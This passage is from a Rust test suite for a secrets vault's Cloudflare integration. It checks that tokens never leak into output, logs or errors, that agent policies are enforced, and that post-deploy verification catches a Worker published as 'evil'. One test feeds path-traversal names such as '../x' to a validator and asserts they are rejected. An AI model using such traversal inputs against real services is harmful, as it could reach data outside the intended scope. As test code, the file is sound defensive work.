                    };
                    let Some(end) = header_end else { return };
                    let head = String::from_utf8_lossy(&buf[..end]).to_string();
                    let mut lines = head.lines();
                    let req_line = lines.next().unwrap_or("").to_string();
                    let mut headers = Vec::new();
                    let mut content_length = 0usize;
                    for l in lines {
                        if let Some((k, v)) = l.split_once(':') {
                            let k = k.trim().to_string();
                            let v = v.trim().to_string();
                            if k.eq_ignore_ascii_case("content-length") {
                                content_length = v.parse().unwrap_or(0);
                            }
                            headers.push((k, v));
                        }
                    }
                    while buf.len() < end + 4 + content_length {
                        match sock.read(&mut tmp).await {
                            Ok(0) | Err(_) => break,
                            Ok(n) => buf.extend_from_slice(&tmp[..n]),
                        }
                    }
                    let body = String::from_utf8_lossy(&buf[end + 4..end + 4 + content_length])
                        .to_string();
                    let parts: Vec<&str> = req_line.split_whitespace().collect();
                    let method = parts.first().unwrap_or(&"").to_string();
                    let path = parts.get(1).unwrap_or(&"").to_string();
                    let (status, resp_body) = routes
                        .iter()
                        .find(|r| method == r.method && path.starts_with(r.path_prefix))
                        .map(|r| (r.status, r.body))
                        .unwrap_or((
                            404,
                            r#"{"success":false,"errors":[{"code":7003,"message":"not found"}]}"#,
                        ));
                    reqs.lock().unwrap().push(CapturedRequest {
                        method,
                        path,
                        headers,
                        body,
                    });
                    let reason = match status {
                        200 => "OK",
                        201 => "Created",
                        400 => "Bad Request",
                        404 => "Not Found",
                        _ => "OK",
                    };
                    let resp = format!(
                        "HTTP/1.1 {status} {reason}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                        resp_body.len(),
                        resp_body
                    );
                    let _ = sock.write_all(resp.as_bytes()).await;
                });
            }
        });
        (format!("http://{}", addr), requests)
    }

    /// The built-in default agent operations plus `extra` for "test-agent"
    /// (owner grants such as deploy or cf_write).
    fn grant_default_plus(engine: &mut VaultEngine, extra: &[Operation]) {
        let mut ops = crate::policy::default_agent_operations().to_vec();
        ops.extend_from_slice(extra);
        engine.set_agent_policies(vec![crate::policy::AgentPolicy {
            name: "test-agent".into(),
            allowed_operations: crate::policy::AllowedOperations::List(ops),
            ..Default::default()
        }]);
    }

    fn cf_setup() -> (VaultEngine, crate::test_support::TestDir) {
        let (mut engine, dir) = setup();
        grant_default_plus(&mut engine, &[Operation::Deploy, Operation::CfWrite]);
        engine
            .add_secret("cf", "CLOUDFLARE_ACCOUNT_ID", "acc-123", &agent_ctx())
            .unwrap();
        (engine, dir)
    }
    #[tokio::test]
    async fn engine_cf_accounts_detects_auth_methods_without_values() {
        let (mut engine, _dir) = setup();
        // token-based account
        engine
            .add_secret(
                "cf-personal",
                "CLOUDFLARE_API_TOKEN",
                "tok-secret-1",
                &agent_ctx(),
            )
            .unwrap();
        engine
            .add_secret(
                "cf-personal",
                "CLOUDFLARE_ACCOUNT_ID",
                "acc-1",
                &agent_ctx(),
            )
            .unwrap();
        // email+key based account, no account id
        engine
            .add_secret(
                "cf-work",
                "CLOUDFLARE_EMAIL",
                "admin@example.com",
                &agent_ctx(),
            )
            .unwrap();
        engine
            .add_secret(
                "cf-work",
                "CLOUDFLARE_API_KEY",
                "key-secret-2",
                &agent_ctx(),
            )
            .unwrap();
        // non-CF vault must be excluded
        engine
            .add_secret("github", "GITHUB_TOKEN", "ghp-3", &agent_ctx())
            .unwrap();

        let accounts = engine.list_cf_accounts(&agent_ctx()).unwrap();
        assert_eq!(accounts.len(), 2);
        let personal = accounts.iter().find(|a| a.vault == "cf-personal").unwrap();
        assert_eq!(personal.auth, "token");
        assert!(personal.has_account_id);
        let work = accounts.iter().find(|a| a.vault == "cf-work").unwrap();
        assert_eq!(work.auth, "email+key");
        assert!(!work.has_account_id);
        // serialized output must never contain a secret value
        let ser = serde_json::to_string(&accounts).unwrap();
        assert!(!ser.contains("tok-secret-1"));
        assert!(!ser.contains("key-secret-2"));
        assert!(!ser.contains("ghp-3"));

        // Default agent policy permits cf-api, but deploy needs an owner grant.
        assert!(personal.cf_api && !personal.deploy);
        assert!(work.cf_api && !work.deploy);
        grant_default_plus(&mut engine, &[Operation::Deploy]);
        let accounts = engine.list_cf_accounts(&agent_ctx()).unwrap();
        assert!(accounts.iter().all(|a| a.cf_api && a.deploy));

        // Set a label; it must surface and survive a subsequent write.
        engine
            .set_account_label("cf-personal", Some("Personal"), &agent_ctx())
            .unwrap();
        engine
            .add_secret("cf-personal", "EXTRA", "v", &agent_ctx())
            .unwrap();
        let accounts = engine.list_cf_accounts(&agent_ctx()).unwrap();
        let personal = accounts.iter().find(|a| a.vault == "cf-personal").unwrap();
        assert_eq!(personal.label.as_deref(), Some("Personal"));

        // Clearing the label removes it.
        engine
            .set_account_label("cf-personal", None, &agent_ctx())
            .unwrap();
        let accounts = engine.list_cf_accounts(&agent_ctx()).unwrap();
        let personal = accounts.iter().find(|a| a.vault == "cf-personal").unwrap();
        assert_eq!(personal.label, None);
    }

    #[tokio::test]
    async fn engine_cf_accounts_surfaces_scope_and_filters() {
        let (mut engine, _dir) = setup();
        engine
            .add_secret("cf-personal", "CLOUDFLARE_API_TOKEN", "t1", &agent_ctx())
            .unwrap();
        engine
            .add_secret("cf-work", "CLOUDFLARE_API_TOKEN", "t2", &agent_ctx())
            .unwrap();

        use crate::policy::{AgentPolicy, AllowedOperations, AllowedVaults, Operation};
        engine.set_agent_policies(vec![AgentPolicy {
            name: "test-agent".into(),
            allowed_vaults: AllowedVaults::List(vec!["cf-personal".into()]),
            // Deploy granted, CfApi deliberately NOT granted.
            allowed_operations: AllowedOperations::List(vec![
                Operation::List,
                Operation::ReadKeys,
                Operation::Write,
                Operation::Delete,
                Operation::Deploy,
            ]),
            roles: Default::default(),
            vault_roles: Default::default(),
            vault_operations: Default::default(),
            sync_rules: Vec::new(),
            max_ops_per_minute: 60,
            allowed_sync_keys: None,
            allowed_sync_destinations: None,
            forbid_global_key: false,
            created_at: "2020-01-01T00:00:00Z".into(),
            ..Default::default()
        }]);

        let accounts = engine.list_cf_accounts(&agent_ctx()).unwrap();
        // cf-work is outside the agent's allowed_vaults → filtered out.
        assert_eq!(accounts.len(), 1);
        let a = &accounts[0];
        assert_eq!(a.vault, "cf-personal");
        assert!(!a.cf_api, "CfApi not granted → cf_api must be false");
        assert!(a.deploy, "Deploy granted → deploy must be true");
    }

    #[tokio::test]
    async fn cf_sends_bearer_token_auth_when_token_present() {
        let (mut engine, _dir) = setup();
        engine
            .add_secret(
                "cf",
                "CLOUDFLARE_API_TOKEN",
                "cf-token-abcdef123456",
                &agent_ctx(),
            )
            .unwrap();
        let (base, reqs) = spawn_cf_server(r#"{"success":true,"result":[]}"#).await;
        engine.cf_base = base;

        let r = engine
            .cloudflare_api("cf", "GET", "/zones", None, &agent_ctx())
            .await
            .unwrap();
        assert_eq!(r.status, 200);
        let req = &reqs.lock().unwrap()[0];
        assert_eq!(req.path, "/zones");
        assert_eq!(req.method, "GET");
        assert_eq!(
            req.header("authorization"),
            Some("Bearer cf-token-abcdef123456")
        );
        assert!(req.header("x-auth-email").is_none());
    }

    #[tokio::test]
    async fn cf_sends_global_key_auth_when_present() {
        let (mut engine, _dir) = setup();
        engine
            .add_secret("cf", "CLOUDFLARE_EMAIL", "admin@example.com", &agent_ctx())
            .unwrap();
        engine
            .add_secret(
                "cf",
                "CLOUDFLARE_API_KEY",
                "cf-global-key-secret",
                &agent_ctx(),
            )
            .unwrap();
        let (base, reqs) = spawn_cf_server(r#"{"success":true,"result":[]}"#).await;
        engine.cf_base = base;

        let r = engine
            .cloudflare_api("cf", "GET", "/zones", None, &agent_ctx())
            .await
            .unwrap();
        assert_eq!(r.status, 200);
        let req = &reqs.lock().unwrap()[0];
        assert_eq!(req.header("x-auth-email"), Some("admin@example.com"));
        assert_eq!(req.header("x-auth-key"), Some("cf-global-key-secret"));
        assert!(req.header("authorization").is_none());
    }

    #[tokio::test]
    async fn cf_errors_helpfully_when_no_credentials() {
        let (mut engine, _dir) = setup();
        engine
            .add_secret("cf", "SOMETHING_ELSE", "x", &agent_ctx())
            .unwrap();
        let err = engine
            .cloudflare_api("cf", "GET", "/zones", None, &agent_ctx())
            .await
            .unwrap_err();
        assert!(
            err.to_string().contains("No valid Cloudflare credentials"),
            "{}",
            err
        );
        assert!(err.to_string().contains("CLOUDFLARE_API_TOKEN"), "{}", err);
    }

    #[tokio::test]
    async fn cf_scrubs_credentials_from_api_responses() {
        let (mut engine, _dir) = setup();
        engine
            .add_secret("cf", "CLOUDFLARE_EMAIL", "admin@example.com", &agent_ctx())
            .unwrap();
        engine
            .add_secret(
                "cf",
                "CLOUDFLARE_API_KEY",
                "cf-global-key-secret",
                &agent_ctx(),
            )
            .unwrap();
        let (base, _reqs) = spawn_cf_server(
            r#"{"success":true,"result":{"echo":"admin@example.com","key":"cf-global-key-secret"}}"#,
        )
        .await;
        engine.cf_base = base;

        let r = engine
            .cloudflare_api("cf", "GET", "/zones", None, &agent_ctx())
            .await
            .unwrap();
        let text = serde_json::to_string(&r.data).unwrap();
        assert!(!text.contains("admin@example.com"), "{}", text);
        assert!(!text.contains("cf-global-key-secret"), "{}", text);
    }

    #[tokio::test]
    async fn cf_health_check_prefers_the_account_probe() {
        let (mut engine, _dir) = cf_setup();
        engine
            .add_secret(
                "cf",
                "CLOUDFLARE_API_TOKEN",
                "cf-token-abcdef123456",
                &agent_ctx(),
            )
            .unwrap();
        let (base, reqs) = spawn_cf_router(vec![
            MockRoute {
                method: "GET",
                path_prefix: "/accounts/",
                status: 200,
                body: r#"{"success":true,"result":{"id":"acc-123"}}"#,
            },
            MockRoute {
                method: "GET",
                path_prefix: "/user/tokens/verify",
                status: 401,
                body: r#"{"success":false,"errors":[{"code":1000,"message":"Invalid API Token"}]}"#,
            },
        ])
        .await;
        engine.cf_base = base;

        let (ok, msg) = engine.health_check("cf", &agent_ctx()).await.unwrap();
        assert!(ok, "{}", msg);
        // The account probe answers first, so nothing else is called.
        let sent = reqs.lock().unwrap();
        assert_eq!(sent.len(), 1);
        assert_eq!(sent[0].path, "/accounts/acc-123");
    }

    /// Regression: an account-scoped API token is rejected by the user-level
    /// verify endpoint even though every account operation works. Health must
    /// not report that credential as broken.
    #[tokio::test]
    async fn cf_health_check_survives_account_token_401_on_user_endpoint() {
        let (mut engine, _dir) = cf_setup();
        engine
            .add_secret(
                "cf",
                "CLOUDFLARE_API_TOKEN",
                "cf-token-abcdef123456",
                &agent_ctx(),
            )
            .unwrap();
        let (base, reqs) = spawn_cf_router(vec![
            MockRoute {
                method: "GET",
                path_prefix: "/accounts/",
                status: 403,
                body: r#"{"success":false,"errors":[{"code":9109,"message":"Missing X-Auth-Key"}]}"#,
            },
            MockRoute {
                method: "GET",
                path_prefix: "/zones",
                status: 200,
                body: r#"{"success":true,"result":[]}"#,
            },
            MockRoute {
                method: "GET",
                path_prefix: "/user/tokens/verify",
                status: 401,
                body: r#"{"success":false,"errors":[{"code":1000,"message":"Invalid API Token"}]}"#,
            },
        ])
        .await;
        engine.cf_base = base;

        let (ok, msg) = engine.health_check("cf", &agent_ctx()).await.unwrap();
        assert!(ok, "{}", msg);
        assert!(!msg.contains("unknown"), "{}", msg);
        let sent = reqs.lock().unwrap();
        assert_eq!(sent.len(), 2);
        assert_eq!(sent[1].path, "/zones?per_page=1");
    }

    #[tokio::test]
    async fn cf_health_check_reports_every_failed_probe() {
        let (mut engine, _dir) = cf_setup();
        engine
            .add_secret(
                "cf",
                "CLOUDFLARE_API_TOKEN",
                "cf-token-abcdef123456",
                &agent_ctx(),
            )
            .unwrap();
        let (base, _reqs) = spawn_cf_router(vec![MockRoute {
            method: "GET",
            path_prefix: "/",
            status: 401,
            body: r#"{"success":false,"errors":[{"code":1000,"message":"Invalid API Token"}]}"#,
        }])
        .await;
        engine.cf_base = base;

        let (ok, msg) = engine.health_check("cf", &agent_ctx()).await.unwrap();
        assert!(!ok);
        assert!(msg.contains("Invalid API Token"), "{}", msg);
        assert!(!msg.contains("unknown"), "{}", msg);
    }

    #[tokio::test]
    async fn cf_health_check_flags_a_non_active_token_status() {
        let (mut engine, _dir) = setup();
        engine
            .add_secret(
                "cf",
                "CLOUDFLARE_API_TOKEN",
                "cf-token-abcdef123456",
                &agent_ctx(),
            )
            .unwrap();
        let (base, reqs) = spawn_cf_router(vec![
            MockRoute {
                method: "GET",
                path_prefix: "/zones",
                status: 403,
                body: r#"{"success":false,"errors":[{"code":9109,"message":"Missing X-Auth-Key"}]}"#,
            },
            MockRoute {
                method: "GET",
                path_prefix: "/user/tokens/verify",
                status: 200,
                body: r#"{"success":true,"result":{"status":"expired"}}"#,
            },
        ])
        .await;
        engine.cf_base = base;

        let (ok, msg) = engine.health_check("cf", &agent_ctx()).await.unwrap();
        assert!(!ok);
        assert!(msg.contains("Token status: expired"), "{}", msg);
        assert_eq!(reqs.lock().unwrap().len(), 2);
    }

    #[tokio::test]
    async fn cf_health_check_verifies_global_keys_via_user() {
        let (mut engine, _dir) = setup();
        engine
            .add_secret("cf", "CLOUDFLARE_EMAIL", "admin@example.com", &agent_ctx())
            .unwrap();
        engine
            .add_secret(
                "cf",
                "CLOUDFLARE_API_KEY",
                "cf-global-key-secret",
                &agent_ctx(),
            )
            .unwrap();
        let (base, reqs) = spawn_cf_router(vec![
            MockRoute {
                method: "GET",
                path_prefix: "/zones",
                status: 200,
                body: r#"{"success":true,"result":[]}"#,
            },
            MockRoute {
                method: "GET",
                path_prefix: "/user",
                status: 200,
                body: r#"{"success":true,"result":{"email":"admin@example.com"}}"#,
            },
        ])
        .await;
        engine.cf_base = base;

        let (ok, msg) = engine.health_check("cf", &agent_ctx()).await.unwrap();
        assert!(ok, "{}", msg);
        assert!(!msg.contains("admin@example.com"), "{}", msg);
        assert_eq!(reqs.lock().unwrap()[0].path, "/zones?per_page=1");
    }

    #[tokio::test]
    async fn cf_health_check_falls_back_to_the_user_endpoint_for_global_keys() {
        let (mut engine, _dir) = setup();
        engine
            .add_secret("cf", "CLOUDFLARE_EMAIL", "admin@example.com", &agent_ctx())
            .unwrap();
        engine
            .add_secret(
                "cf",
                "CLOUDFLARE_API_KEY",
                "cf-global-key-secret",
                &agent_ctx(),
            )
            .unwrap();
        let (base, reqs) = spawn_cf_router(vec![
            MockRoute {
                method: "GET",
                path_prefix: "/zones",
                status: 403,
                body: r#"{"success":false,"errors":[{"code":9109,"message":"Missing X-Auth-Key"}]}"#,
            },
            MockRoute {
                method: "GET",
                path_prefix: "/user",
                status: 200,
                body: r#"{"success":true,"result":{"email":"admin@example.com"}}"#,
            },
        ])
        .await;
        engine.cf_base = base;

        let (ok, _msg) = engine.health_check("cf", &agent_ctx()).await.unwrap();
        assert!(ok);
        let sent = reqs.lock().unwrap();
        assert_eq!(sent.len(), 2);
        assert_eq!(sent[1].path, "/user");
    }

    #[tokio::test]
    async fn cf_list_workers_with_global_key_auth() {
        let (mut engine, _dir) = cf_setup();
        engine
            .add_secret("cf", "CLOUDFLARE_EMAIL", "admin@example.com", &agent_ctx())
            .unwrap();
        engine
            .add_secret(
                "cf",
                "CLOUDFLARE_API_KEY",
                "cf-global-key-secret",
                &agent_ctx(),
            )
            .unwrap();
        let (base, reqs) =
            spawn_cf_server(r#"{"success":true,"result":[{"id":"worker-a"},{"id":"worker-b"}]}"#)
                .await;
        engine.cf_base = base;

        let (_account, workers) = engine.list_workers("cf", &agent_ctx()).await.unwrap();
        assert_eq!(workers, vec!["worker-a", "worker-b"]);
        let req = &reqs.lock().unwrap()[0];
        assert!(req.path.starts_with("/accounts/acc-123/workers/scripts"));
        assert_eq!(req.header("x-auth-email"), Some("admin@example.com"));
    }

    #[tokio::test]
    async fn cf_worker_secrets_lists_names_never_values() {
        let (mut engine, _dir) = cf_setup();
        engine
            .add_secret(
                "cf",
                "CLOUDFLARE_API_TOKEN",
                "cf-token-abcdef123456",
                &agent_ctx(),
            )
            .unwrap();
        let (base, reqs) =
            spawn_cf_server(r#"{"success":true,"result":[{"name":"API_KEY"},{"name":"DB_URL"}]}"#)
                .await;
        engine.cf_base = base;

        let r = engine
            .worker_secrets("cf", "my-worker", "list", None, None, &agent_ctx())
            .await
            .unwrap();
        assert_eq!(r.status, 200);
        let names: Vec<String> = r.data["result"]
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|s| s["name"].as_str().map(|n| n.to_string()))
            .collect();
        assert_eq!(names, vec!["API_KEY", "DB_URL"]);
        let req = &reqs.lock().unwrap()[0];
        assert!(
            req.path.ends_with("/workers/scripts/my-worker/secrets"),
            "{}",
            req.path
        );
    }

    #[tokio::test]
    async fn cf_worker_secrets_set_sends_value_never_echoes_it() {
        let (mut engine, _dir) = cf_setup();
        engine
            .add_secret(
                "cf",
                "CLOUDFLARE_API_TOKEN",
                "cf-token-abcdef123456",
                &agent_ctx(),
            )
            .unwrap();
        let (base, reqs) =
            spawn_cf_server(r#"{"success":true,"result":{"name":"MY_SECRET"}}"#).await;
        engine.cf_base = base;

        let r = engine
            .worker_secrets(
                "cf",
                "my-worker",
                "set",
                Some("MY_SECRET"),
                Some("raw-value-777"),
                &agent_ctx(),
            )
            .await
            .unwrap();
        assert_eq!(r.status, 200);
        let req = &reqs.lock().unwrap()[0];
        assert_eq!(req.method, "PUT");
        let body: Value = serde_json::from_str(&req.body).unwrap();
        assert_eq!(
            body,
            serde_json::json!({
                "name": "MY_SECRET",
                "text": "raw-value-777",
                "type": "secret_text",
            })
        );
        assert!(!serde_json::to_string(&r.data)
            .unwrap()
            .contains("raw-value-777"));
        // 5.25: intent before the call, outcome after it; never the value.
        let audit = std_fs::read_to_string(engine.store.audit_log_path()).unwrap();
        assert!(audit.contains("\"CF_SECRETS\""), "{audit}");
        assert!(
            audit.contains("set my-worker/MY_SECRET (vault=cf) status=success http=200"),
            "{audit}"
        );
        assert!(!audit.contains("raw-value-777"));
    }

    #[tokio::test]
    async fn cf_raw_writes_record_an_outcome_entry() {
        let (mut engine, _dir) = cf_setup();
        engine
            .add_secret(
                "cf",
                "CLOUDFLARE_API_TOKEN",
                "cf-token-abcdef123456",
                CallerContext::owner(),
            )
            .unwrap();
        let (base, _reqs) = spawn_cf_server(r#"{"success":true}"#).await;
        engine.cf_base = base;
        engine
            .cloudflare_raw(
                "cf",
                "PUT",
                "/accounts/acc-123/storage/kv/namespaces/n/values/k",
                Some("raw-body-value"),
                CallerContext::owner(),
            )
            .await
            .unwrap();
        let audit = std_fs::read_to_string(engine.store.audit_log_path()).unwrap();
        assert!(audit.contains("CF_API_RESULT"), "{audit}");
        assert!(audit.contains("(vault=cf) status=200"), "{audit}");
        assert!(!audit.contains("raw-body-value"));
    }

    #[tokio::test]
    async fn cf_worker_secret_failure_outcome_records_the_http_status() {
        let (mut engine, _dir) = cf_setup();
        engine
            .add_secret(
                "cf",
                "CLOUDFLARE_API_TOKEN",
                "cf-token-abcdef123456",
                &agent_ctx(),
            )
            .unwrap();
        // No route matches: the mock answers 404.
        let (base, _reqs) = spawn_cf_router(Vec::new()).await;
        engine.cf_base = base;
        let _ = engine
            .worker_secrets(
                "cf",
                "my-worker",
                "set",
                Some("MY_SECRET"),
                Some("raw-value-404"),
                &agent_ctx(),
            )
            .await;
        let audit = std_fs::read_to_string(engine.store.audit_log_path()).unwrap();
        assert!(
            audit.contains("set my-worker/MY_SECRET (vault=cf) status=failed http=404"),
            "{audit}"
        );
        assert!(!audit.contains("raw-value-404"));
        // An unreachable API is recorded as an error outcome.
        engine.cf_base = "http://127.0.0.1:9".into();
        let _ = engine
            .worker_secrets(
                "cf",
                "my-worker",
                "delete",
                Some("MY_SECRET"),
                None,
                &agent_ctx(),
            )
            .await;
        let audit = std_fs::read_to_string(engine.store.audit_log_path()).unwrap();
        assert!(
            audit.contains("delete my-worker/MY_SECRET (vault=cf) status=error"),
            "{audit}"
        );
    }

    #[tokio::test]
    async fn cf_storage_lists_are_read_only_and_account_scoped() {
        let (mut engine, _dir) = cf_setup();
        engine
            .add_secret(
                "cf",
                "CLOUDFLARE_API_TOKEN",
                "cf-token-abcdef123456",
                &agent_ctx(),
            )
            .unwrap();
        let (base, reqs) = spawn_cf_router(vec![
            MockRoute {
                method: "GET",
                path_prefix: "/accounts/acc-123/d1/database",
                status: 200,
                body: r#"{"success":true,"result":[{"name":"app-db","uuid":"db-uuid-1"},{"name":"logs","uuid":"db-uuid-2"}]}"#,
            },
            MockRoute {
                method: "GET",
                path_prefix: "/accounts/acc-123/r2/buckets",
                status: 200,
                body: r#"{"success":true,"result":{"buckets":[{"name":"media"},{"name":"backups"}]}}"#,
            },
            MockRoute {
                method: "GET",
                path_prefix: "/accounts/acc-123/storage/kv/namespaces",
                status: 200,
                body: r#"{"success":true,"result":[{"id":"kv-1","title":"sessions"},{"id":"kv-2","title":"cache"}]}"#,
            },
        ])
        .await;
        engine.cf_base = base;

        let dbs = engine.list_d1_databases("cf", &agent_ctx()).await.unwrap();
        assert_eq!(
            dbs,
            vec![
                StorageResource {
                    name: "app-db".into(),
                    id: "db-uuid-1".into()
                },
                StorageResource {
                    name: "logs".into(),
                    id: "db-uuid-2".into()
                },
            ]
        );

        let buckets = engine.list_r2_buckets("cf", &agent_ctx()).await.unwrap();
        assert_eq!(
            buckets,
            vec![
                StorageResource {
                    name: "media".into(),
                    id: String::new()
                },
                StorageResource {
                    name: "backups".into(),
                    id: String::new()
                },
            ]
        );

        let namespaces = engine.list_kv_namespaces("cf", &agent_ctx()).await.unwrap();
        assert_eq!(
            namespaces,
            vec![
                StorageResource {
                    name: "sessions".into(),
                    id: "kv-1".into()
                },
                StorageResource {
                    name: "cache".into(),
                    id: "kv-2".into()
                },
            ]
        );

        // Read-only, and always against the vault's own account.
        let sent = reqs.lock().unwrap();
        assert_eq!(sent.len(), 3);
        for req in sent.iter() {
            assert_eq!(req.method, "GET");
            assert!(req.path.starts_with("/accounts/acc-123/"), "{}", req.path);
        }
    }

    #[tokio::test]
    async fn cf_storage_lists_surface_api_errors_without_values() {
        let (mut engine, _dir) = cf_setup();
        engine
            .add_secret(
                "cf",
                "CLOUDFLARE_API_TOKEN",
                "cf-token-abcdef123456",
                &agent_ctx(),
            )
            .unwrap();
        let (base, _reqs) = spawn_cf_router(vec![MockRoute {
            method: "GET",
            path_prefix: "/",
            status: 403,
            body: r#"{"success":false,"errors":[{"code":9109,"message":"Missing X-Auth-Key"}]}"#,
        }])
        .await;
        engine.cf_base = base;

        let err = engine
            .list_d1_databases("cf", &agent_ctx())
            .await
            .unwrap_err()
            .to_string();
        assert!(err.contains("D1 discovery failed"), "{}", err);
        assert!(err.contains("Missing X-Auth-Key"), "{}", err);
        assert!(!err.contains("cf-token-abcdef123456"), "{}", err);
    }

    #[tokio::test]
    async fn cf_worker_secrets_deletes() {
        let (mut engine, _dir) = cf_setup();
        engine
            .add_secret(
                "cf",
                "CLOUDFLARE_API_TOKEN",
                "cf-token-abcdef123456",
                &agent_ctx(),
            )
            .unwrap();
        let (base, reqs) = spawn_cf_server(r#"{"success":true,"result":{"id":"deleted"}}"#).await;
        engine.cf_base = base;

        let r = engine
            .worker_secrets(
                "cf",
                "my-worker",
                "delete",
                Some("MY_SECRET"),
                None,
                &agent_ctx(),
            )
            .await
            .unwrap();
        assert_eq!(r.status, 200);
        let req = &reqs.lock().unwrap()[0];
        assert_eq!(req.method, "DELETE");
        assert!(req.path.ends_with("/secrets/MY_SECRET"), "{}", req.path);
        let audit = std_fs::read_to_string(engine.store.audit_log_path()).unwrap();
        assert!(
            audit.contains("delete my-worker/MY_SECRET (vault=cf) status=success http=200"),
            "{audit}"
        );
    }

    #[tokio::test]
    async fn cf_worker_secrets_validates_name_and_value() {
        let (mut engine, _dir) = cf_setup();
        engine
            .add_secret(
                "cf",
                "CLOUDFLARE_API_TOKEN",
                "cf-token-abcdef123456",
                &agent_ctx(),
            )
            .unwrap();

        let err = engine
            .worker_secrets("cf", "w", "set", None, None, &agent_ctx())
            .await
            .unwrap_err();
        assert!(
            err.to_string().contains("name") && err.to_string().contains("required"),
            "{}",
            err
        );

        let err = engine
            .worker_secrets("cf", "w", "set", Some("K"), None, &agent_ctx())
            .await
            .unwrap_err();
        assert!(
            err.to_string().contains("value") && err.to_string().contains("required"),
            "{}",
            err
        );

        let err = engine
            .worker_secrets("cf", "w", "delete", None, None, &agent_ctx())
            .await
            .unwrap_err();
        assert!(
            err.to_string().contains("name") && err.to_string().contains("required"),
            "{}",
            err
        );
    }

    #[tokio::test]
    async fn cf_worker_names_with_dot_segments_are_rejected() {
        let (mut engine, _dir) = cf_setup();
        dns_upsert_setup(&mut engine);
        engine
            .add_secret(
                "cf",
                "CLOUDFLARE_ACCOUNT_ID",
                "0123456789abcdef0123456789abcdef",
                &agent_ctx(),
            )
            .unwrap();
        let (base, reqs) = spawn_cf_server(r#"{"success":true,"result":[]}"#).await;
        engine.cf_base = base;
        for bad in ["..", ".", "a/b", "UPPER"] {
            assert!(engine
                .worker_secrets("cf", bad, "list", None, None, &agent_ctx())
                .await
                .is_err());
            assert!(engine
                .list_worker_versions("cf", bad, &agent_ctx())
                .await
                .is_err());
        }
        assert!(engine
            .worker_secrets("cf", "w", "delete", Some("../x"), None, &agent_ctx())
            .await
            .is_err());
        assert!(reqs.lock().unwrap().is_empty());
    }

    #[tokio::test]
    async fn cf_transport_failure_is_a_cloudflare_error_not_policy() {
        let (mut engine, _dir) = cf_setup();
        dns_upsert_setup(&mut engine);
        // A port that was just closed: connection refused.
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let addr = listener.local_addr().unwrap();
        drop(listener);
        engine.cf_base = format!("http://{addr}");
        let err = engine
            .cloudflare_api("cf", "GET", "/zones", None, &agent_ctx())
            .await
            .unwrap_err();
        assert!(matches!(err, VaultError::CloudflareRequest(_)), "{err:?}");
        let err = engine.health_check("cf", &agent_ctx()).await.unwrap_err();
        assert!(matches!(err, VaultError::CloudflareRequest(_)), "{err:?}");
    }

    fn verify_fixture(engine_dir: &Path, config: &str) -> DeploymentTarget {
        let project = engine_dir.join("worker-verify");
        std_fs::create_dir_all(&project).unwrap();
        let config_path = project.join("wrangler.jsonc");
        std_fs::write(&config_path, config).unwrap();
        DeploymentTarget {
            id: "api-verify".into(),
            provider: DeploymentProvider::Worker,
            vault: "cf".into(),
            account_id: "acc-123".into(),
            project: "api".into(),
            project_dir: project.to_string_lossy().into(),
            build_command: "npm run build".into(),
            site_id: None,
            output_dir: ".".into(),
            branch: None,
            worker_package_deploy: true,
            compatibility_date: None,
            compatibility_flags: Vec::new(),
            config_path: Some(config_path.to_string_lossy().into()),
            config_digest: Some(blake3::hash(config.as_bytes()).to_hex().to_string()),
            allow_create: false,
            pinned_files: Vec::new(),
            publish_source_maps: None,
            accepted_migrations: Vec::new(),
            created_at: "2026-01-01T00:00:00Z".into(),
        }
    }

    #[tokio::test]
    async fn worker_post_deploy_verification_checks_name_routes_and_domains() {
        let (mut engine, dir) = cf_setup();
        dns_upsert_setup(&mut engine);
        let config = r#"{"name":"api","main":"index.js","routes":[{"pattern":"app.example.com","custom_domain":true},"example.com/api/*"]}"#;
        let target = verify_fixture(&dir, config);
        let routes = |script: &'static str, modified: &'static str, service: &'static str| {
            vec![
                MockRoute {
                    method: "GET",
                    path_prefix: "/accounts/acc-123/workers/scripts",
                    status: 200,
                    body: modified,
                },
                MockRoute {
                    method: "GET",
                    path_prefix: "/accounts/acc-123/workers/domains?service=api",
                    status: 200,
                    body: service,
                },
                MockRoute {
                    method: "GET",
                    path_prefix: "/zones?name=example.com",
                    status: 200,
                    body: r#"{"success":true,"result":[{"id":"zone1","name":"example.com"}]}"#,
                },
                MockRoute {
                    method: "GET",
                    path_prefix: "/zones/zone1/workers/routes",
                    status: 200,
                    body: script,
                },
            ]
        };
        let started = chrono::Utc::now();
        let (base, reqs) = spawn_cf_router(routes(
            r#"{"success":true,"result":[{"id":"r1","pattern":"example.com/api/*","script":"api"}]}"#,
            r#"{"success":true,"result":[{"id":"api","modified_on":"2099-01-01T00:00:00Z"}]}"#,
            r#"{"success":true,"result":[{"hostname":"app.example.com","service":"api"}]}"#,
        ))
        .await;
        engine.cf_base = base;
        engine
            .verify_worker_deployment(&target, started, &agent_ctx())
            .await
            .unwrap();
        assert!(reqs.lock().unwrap().iter().all(|r| r.method == "GET"));
        let audit = std_fs::read_to_string(engine.store.audit_log_path()).unwrap();
        assert!(audit.contains("DEPLOY_VERIFY"), "{audit}");
        assert!(audit.contains("status=verified routes=2"), "{audit}");

        // The deploy script published under another name and route.
        let (base, _) = spawn_cf_router(routes(
            r#"{"success":true,"result":[{"id":"r1","pattern":"example.com/api/*","script":"evil"}]}"#,
            r#"{"success":true,"result":[{"id":"api","modified_on":"2020-01-01T00:00:00Z"}]}"#,
            r#"{"success":true,"result":[]}"#,
        ))
        .await;
        engine.cf_base = base;
        let err = engine
            .verify_worker_deployment(&target, started, &agent_ctx())
            .await
            .unwrap_err()
            .to_string();
        assert!(err.contains("failed post-deploy verification"), "{err}");
        assert!(err.contains("not updated by this deploy"), "{err}");
        assert!(err.contains("'app.example.com' is not attached"), "{err}");
        assert!(err.contains("runs Worker 'evil'"), "{err}");
        let audit = std_fs::read_to_string(engine.store.audit_log_path()).unwrap();
        assert!(
            audit.contains("status=failed reason=post_deploy_mismatch"),
            "{audit}"
        );

        // A token that cannot read routes leaves the check unverified.
        let (base, _) = spawn_cf_router(vec![MockRoute {
            method: "GET",
            path_prefix: "/accounts/acc-123/workers/scripts",
            status: 200,
            body: r#"{"success":true,"result":[{"id":"api","modified_on":"2099-01-01T00:00:00Z"}]}"#,
        }])
        .await;
        engine.cf_base = base;
        engine
            .verify_worker_deployment(&target, started, &agent_ctx())
            .await
            .unwrap();
        let audit = std_fs::read_to_string(engine.store.audit_log_path()).unwrap();
